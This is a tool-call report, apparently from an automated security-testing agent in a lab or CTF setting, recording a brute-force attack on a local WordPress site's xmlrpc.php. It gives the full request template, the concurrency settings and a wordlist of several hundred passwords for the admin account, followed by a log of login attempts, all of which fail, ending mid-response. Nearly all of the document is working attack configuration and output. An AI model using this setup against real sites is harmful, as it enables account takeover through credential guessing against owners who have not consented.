# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mq8cjfB0R2VJpw1iiOOVxIhXpv
- **Identifier**: xmlrpc_brute_500

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: <?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>{{params(pw)}}</string></value></param></params></methodCall>
concurrent: 5
content-type: text/xml
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 800
max-requests: 500
method: POST
query: {}
redirect-times: 3
regexp-match: isAdmin
runtime_id: d3b52d09-e3d2-4a79-86d2-b79f466c1a0c
timeout: 10
url: http://127.0.0.1:32828/xmlrpc.php
variables:
    pw:
        - password
        - "123456"
        - admin
        - flag
        - wordpress
        - rce
        - RCE
        - test
        - root
        - qwerty
        - "123456789"
        - letmein
        - welcome
        - monkey
        - dragon
        - "111111"
        - abc123
        - iloveyou
        - admin123
        - password1
        - password123
        - P@ssw0rd
        - P@ssword1
        - changeme
        - secret
        - toor
        - administrator
        - wpadmin
        - wordpressadmin
        - flagflag
        - flag123
        - flagpassword
        - getflag
        - ctf
        - ctf123
        - s3cr3t
        - s3cret
        - hacker
        - hackme
        - pentest
        - pentest123
        - "123123"
        - "1234"
        - "12345"
        - "12345678"
        - "1234567890"
        - "654321"
        - "696969"
        - "777777"
        - "888888"
        - "999999"
        - "000000"
        - "11111111"
        - "121212"
        - "131313"
        - "159753"
        - "222222"
        - abcdef
        - ashley
        - babygirl
        - bailey
        - baseball
        - basketball
        - batman
        - bear
        - biteme
        - buster
        - charlie
        - cheese
        - chocolate
        - cluster
        - computer
        - cookie
        - corvette
        - cowboy
        - daniel
        - dennis
        - diamond
        - dolphins
        - eagle1
        - falcon
        - fender
        - ferrari
        - flower
        - football
        - freedom
        - gandalf
        - gateway
        - ginger
        - golden
        - golfer
        - gordon
        - green
        - guitar
        - harley
        - hello
        - hockey
        - houston
        - hunter
        - iceman
        - internet
        - jackson
        - jasmine
        - jennifer
        - jessica
        - jordan
        - joshua
        - junior
        - justin
        - knight
        - lakers
        - liverpool
        - love
        - lover
        - lucky
        - maggie
        - maverick
        - matrix
        - mercedes
        - merlin
        - michael
        - mickey
        - michelle
        - mother
        - nascar
        - ncc1701
        - nicole
        - orange
        - pass
        - passion
        - pepper
        - phoenix
        - player
        - please
        - pookie
        - princess
        - purple
        - rabbit
        - rainbow
        - ranger
        - razz
        - redsox
        - robert
        - rocket
        - rosebud
        - runner
        - sammy
        - samsung
        - scooter
        - scorpio
        - shadow
        - sheldon
        - silver
        - slayer
        - smokey
        - soccer
        - sparky
        - spider
        - spirit
        - starwars
        - steelers
        - summer
        - sunshine
        - superman
        - sweety
        - taylor
        - tennis
        - thumper
        - tiger
        - tomcat
        - topgun
        - trustno1
        - tucker
        - turtle
        - victor
        - viking
        - walter
        - warrior
        - whisky
        - william
        - willie
        - wilson
        - winner
        - winter
        - wizard
        - xavier
        - yankees
        - yellow
        - zaq12wsx
        - zaq1zaq1
        - qwer1234
        - qazwsx
        - asdf
        - asdfgh
        - zxcvbn
        - 123qwe
        - 1qaz2wsx
        - 1q2w3e4r
        - 1q2w3e
        - q1w2e3
        - a1b2c3
        - passw0rd
        - pa55word
        - p4ssw0rd
        - letmein1
        - letmein2
        - trustme
        - opensesame
        - swordfish
        - master
        - matrix123
        - ninja
        - ninja123
        - starcraft
        - warcraft
        - minecraft
        - minecraft123
        - gogogo
        - testing
        - tester
        - test123
        - guest
        - guest123
        - user
        - user123
        - login
        - login123
        - admin1
        - admin2
        - admins
        - administrator1
        - root123
        - rootroot
        - toroot
        - shell
        - shell123
        - webshell
        - cmd
        - cmd123
        - system
        - system123
        - passwd
        - rootpass
        - adminpass
        - wpadmin123
        - wordpress123
        - wordpress1
        - wpsuperadmin
        - superadmin
        - superman123
        - siteadmin
        - flagadmin
        - flagget
        - rceadmin
        - rce123
        - rcepass
        - gimme
        - gimme123
        - please123
        - prettyplease
        - letsgo
        - hackerman
        - "1337"
        - leet
        - 1337pass
        - pwn
        - pwned
        - pwnage
        - owned
        - ownage
        - exploit
        - exploit123
        - vulnerable
        - security
        - secure123
        - defcon
        - metasploit
        - burp
        - kali
        - kalipass
        - toor123
        - bash
        - linux
        - linux123
        - ubuntu
        - debian
        - debianpass
        - apache
        - apachepass
        - php
        - php123
        - mysql
        - mysqlpass
        - dbpass
        - database
        - dbsuperpass
        - sitedb
        - wordpressdb
        - changeme123
        - changeme1
        - default
        - default123
        - adminadmin
        - adminadmin123
        - aabbcc
        - aabbccdd
        - abcabc
        - abcd1234
        - abcdefgh
        - alpha
        - bravo
        - charlie123
        - delta
        - echo123
        - foxtrot
        - golf123
        - hotel123
        - india123
        - juliet
        - kilo
        - lima
        - mike
        - november
        - oscar
        - papa
        - quebec
        - romeo
        - sierra
        - tango
        - uniform
        - victor123
        - whiskey
        - xray
        - yankee
        - zulu
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 61,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/xmlrpc.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "isAdmin",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: text/xml\r\nContent-Length: 228\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"utf-8\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003epassword\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 454,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1694954569.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_received": true,
      "response_size": 632,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32828/xmlrpc.php"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 46,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/xmlrpc.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "isAdmin",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: text/xml\r\nContent-Length: 226\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"utf-8\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003e123456\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 452,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-558024336.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_received": true,
      "response_size": 632,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32828/xmlrpc.php"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 51,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/xmlrpc.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "isAdmin",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: text/xml\r\nContent-Length: 225\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"utf-8\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 451,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2185780694.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_received": true,
      "response_size": 632,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32828/xmlrpc.php"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 57,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/xmlrpc.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "isAdmin",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: text/xml\r\nContent-Length: 224\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"utf-8\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eflag\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 450,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3522984939.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_received": true,
      "response_size": 632,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32828/xmlrpc.php"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 44,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/xmlrpc.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "isAdmin",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /xmlrpc.php HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: text/xml\r\nContent-Length: 229\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"utf-8\"?\u003e\u003cmethodCall\u003e\u003cmethodName\u003ewp.getUsersBlogs\u003c/methodName\u003e\u003cparams\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003eadmin\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003cparam\u003e\u003cvalue\u003e\u003cstring\u003ewordpress\u003c/string\u003e\u003c/value\u003e\u003c/param\u003e\u003c/params\u003e\u003c/methodCall\u003e",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 455,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u003c/methodResponse\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-618155730.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 19:27:01 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nX-Powered-By: PHP/8.3.31\r\nConnection: close\r\nVary: Accept-Encoding\r\nContent-Type: text/xml; charset=UTF-8\r\nContent-Length: 416\r\n\r\n\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\n\u003cmethodResponse\u003e\n  \u003cfault\u003e\n    \u003cvalue\u003e\n      \u003cstruct\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultCode\u003c/name\u003e\n          \u003cvalue\u003e\u003cint\u003e403\u003c/int\u003e\u003c/value\u003e\n        \u003c/member\u003e\n        \u003cmember\u003e\n          \u003cname\u003efaultString\u003c/name\u003e\n          \u003cvalue\u003e\u003cstring\u003eNombre de usuario o contraseña incorrectos.\u003c/string\u003e\u003c/value\u003e\n        \u003c/member\u003e\n      \u003c/struct\u003e\n    \u003c/value\u003e\n  \u003c/fault\u003e\n\u

... [truncated 544091 tokens, 1278511 bytes and 13410 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #22 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 32ms
request #22 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 228

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>P@ssw0rd</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-382587647.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #23 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 62ms
request #23 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 229

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>P@ssword1</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-518607018.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #24 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 55ms
request #24 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 228

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>changeme</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-953300505.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #25 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 55ms
request #25 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 226

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>secret</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3714171302.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
Content-Type: text/xml; charset=UTF-8
Content-Length: 416

<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Nombre de usuario o contraseña incorrectos.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>

Regexp Match: not found

--- Request #26 ---
URL: http://127.0.0.1:32828/xmlrpc.php
Path: /xmlrpc.php
HTTPS: false
Status: 200
Size: 416 bytes
Duration: 51ms
request #26 packet (preview):
POST /xmlrpc.php HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: text/xml
Content-Length: 224

<?xml version="1.0" encoding="utf-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>toor</string></value></param></params></methodCall>
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3555313974.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:27:01 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
Connection: close
Vary: Accept-Encoding
